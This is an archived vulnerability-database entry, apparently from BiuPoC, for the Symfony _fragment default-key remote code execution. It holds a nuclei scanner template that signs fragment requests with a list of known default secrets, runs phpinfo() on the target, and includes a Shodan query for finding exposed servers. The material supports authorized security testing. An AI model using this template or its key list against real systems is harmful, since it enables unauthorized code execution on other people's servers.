---
title: 'symfony-rce: Symfony _fragment - Default Key RCE'
cve: ''
severity: 高危
type: ''
vendor: sensiolabs
product: symfony
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/symfony/symfony-default-key-rce.yaml
biupoc_url: https://poc.biu.life/ti/gd5Mi7Oac5uGQ0FexuglUSxXG36C6vNAVfAqZuMDqg4hsXnyh8LISAcXO-KIpP_tKVsJCenG5TvTkHE8iHlaJbAj8w
references:
- https://pentest-tools.com/vulnerabilities-exploits/symfony-fragment-default-key-rce_26032
- https://blog.lexfo.fr/symfony-secret-fragment.html
- https://medium.com/@bxrowski0x/3-symfony-rce-a-peek-behind-the-curtain-83da5433e149
- https://www.acunetix.com/vulnerabilities/web/symfony-rce-via-weak-predictable-app_secret/
- https://www.tenable.com/plugins/was/112685
- https://github.com/ambionics/symfony-exploits
- https://grumpz.net/finding-a-basic-rce-vulnerability-on-a-prominent-news-channel
- https://www.securitum.com/symfony_profiler_data_leaks_and_remote_code_execution.html
- https://www.ambionics.io/blog/symfony-secret-fragment
---

# symfony-rce: Symfony _fragment - Default Key RCE

> 数据来源：[BiuPoC](https://poc.biu.life/ti/gd5Mi7Oac5uGQ0FexuglUSxXG36C6vNAVfAqZuMDqg4hsXnyh8LISAcXO-KIpP_tKVsJCenG5TvTkHE8iHlaJbAj8w) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：symfony
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Symfony servers support a "/_fragment" command that allows clients to provide custom PHP commands and return the HTML output.This template checks to see if they also use a popular default secret key for remote command execution.

## PoC

```yaml
id: symfony-rce

info:
  name: Symfony _fragment - Default Key RCE
  author: Yablargo
  severity: critical
  description: |
    Symfony servers support a "/_fragment" command that allows clients to provide custom PHP commands and return the HTML output.
    This template checks to see if they also use a popular default secret key for remote command execution.
  reference:
    - https://portswigger.net/daily-swig/symfony-based-websites-open-to-rce-attack-research-finds
    - https://medium.com/@m4cddr/how-i-got-rce-in-10-websites-26dd87441f22
    - https://al1z4deh.medium.com/how-i-hacked-28-sites-at-once-rce-5458211048d5
    - https://github.com/ambionics/symfony-exploits
  metadata:
    max-request: 12
    shodan-query: http.html:"Symfony Profiler"
    verified: true
  tags: rce,symfony,misconfig,vuln

variables:
  badsecretkey: 'ThisIsAlmostCertainlyNotIt'
  uri_part: '_fragment?_path=what%3D-1%26_controller%3Dphpinfo'

flow: http(1) && http(2)

http:
  - method: GET
    path:
      - '{{BaseURL}}/{{uri_part}}&_hash={{url_encode(base64(hex_decode(hmac("sha256","{{BaseURL}}/{{uri_part}}",badsecretkey))))}}'

    matchers:
      - type: dsl
        dsl:
          - "status_code == 403"
          - "contains(body, 'symfony')"
        condition: and
        internal: true

  - method: GET
    path:
      - '{{BaseURL}}/{{uri_part}}&_hash={{url_encode(base64(hex_decode(hmac("sha256","{{BaseURL}}/{{uri_part}}",secretkey))))}}'

    payloads:
      secretkey:
        - ThisTokenIsNotSoSecretChangeIt
        - ThisEzPlatformTokenIsNotSoSecret_PleaseChangeIt
        - xxxxxxxaxaxaxa
        - 97829395eda62d81f37980176ded371a
        - YOUR_APP_SECRET
        - 879a6adeceeccbdc835a19f7e3aad7e8
        - some_new_secret_123
        - f96c2d666ace1278ec4c9e2304381bc3
        - 7d41a4acde33432b1d51eae15a301550
        - 236cd9304bb88b11e2bb4d56108dffa8
        - 8cfa2bd0b50b7db00e9c186be68f7ce7465123

    matchers-condition: and
    matchers:
      - type: dsl
        dsl:
          - "status_code == 200"
          - "contains(body, 'PHP Version')"
          - "contains(body, 'PHP License')"
          - "contains(body, 'symfony')"
        condition: and
# digest: 4b0a00483046022100a81790ceafa2e58399de488690a3f9ba2fd0eb2659f43029a3019ad4c02d09e6022100f1453a5d8c737edc24b70bd83dd59a7cc1b14a5e05d8c7c8d6b99afb7c99ab6d:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_symfony-rce-symfony-fragment-default-key-rce.yaml`](../../pocs/2025/2025_symfony-rce-symfony-fragment-default-key-rce.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/symfony/symfony-default-key-rce.yaml
- https://pentest-tools.com/vulnerabilities-exploits/symfony-fragment-default-key-rce_26032
- https://blog.lexfo.fr/symfony-secret-fragment.html
- https://medium.com/@bxrowski0x/3-symfony-rce-a-peek-behind-the-curtain-83da5433e149
- https://www.acunetix.com/vulnerabilities/web/symfony-rce-via-weak-predictable-app_secret/
- https://www.tenable.com/plugins/was/112685
- https://github.com/ambionics/symfony-exploits
- https://grumpz.net/finding-a-basic-rce-vulnerability-on-a-prominent-news-channel
- https://www.securitum.com/symfony_profiler_data_leaks_and_remote_code_execution.html
- https://www.ambionics.io/blog/symfony-secret-fragment
